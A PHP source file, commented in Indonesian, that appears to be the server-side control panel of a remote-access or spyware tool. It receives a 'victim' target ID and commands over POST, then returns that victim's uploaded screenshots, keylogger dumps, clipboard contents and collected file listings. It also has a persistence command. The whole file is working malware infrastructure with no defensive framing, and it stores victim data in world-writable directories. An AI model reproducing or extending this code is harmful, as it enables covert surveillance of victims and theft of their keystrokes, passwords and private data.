<?php
header("Content-Type: text/plain");
$target_id = $_POST['target'] ?? 'victim1';
$cmd = $_POST['cmd'] ?? '';

// Directory buat nyimpen data tiap target
$data_dir = "clients/$target_id/";
if (!file_exists($data_dir)) mkdir($data_dir, 0777, true);

switch($cmd) {
    case 'screenshot':
        // Target harus upload screenshot ke sini
        echo "[*] Waiting for screenshot from $target_id...\n";
        $screenshot_file = $data_dir . "screenshot.png";
        if (file_exists($screenshot_file)) {
            echo "[+] Last screenshot: " . base64_encode(file_get_contents($screenshot_file));
        } else {
            echo "[-] No screenshot yet. Make sure target client is running.";
        }
        break;
        
    case 'keylog_start':
        file_put_contents($data_dir . "keylog.txt", "[STARTED at " . date('Y-m-d H:i:s') . "]\n");
        echo "[+] Keylogger started on $target_id\n";
        break;
        
    case 'keylog_dump':
        $log = file_get_contents($data_dir . "keylog.txt");
        echo "[*] Keylog data:\n" . ($log ?: "[-] No keylog data yet.");
        break;
        
    case 'clipboard':
        $clip = file_get_contents($data_dir . "clipboard.txt");
        echo "[+] Clipboard: " . ($clip ?: "[empty]");
        break;
        
    case 'files':
        $files = scandir($data_dir);
        echo "[*] Files from $target_id:\n";
        foreach($files as $f) {
            if($f != '.' && $f != '..') echo " - $f\n";
        }
        break;
        
    case 'persist':
        echo "[+] Persistence command sent to $target_id\n";
        break;
        
    default:
        echo "[-] Unknown command: $cmd";
}
?>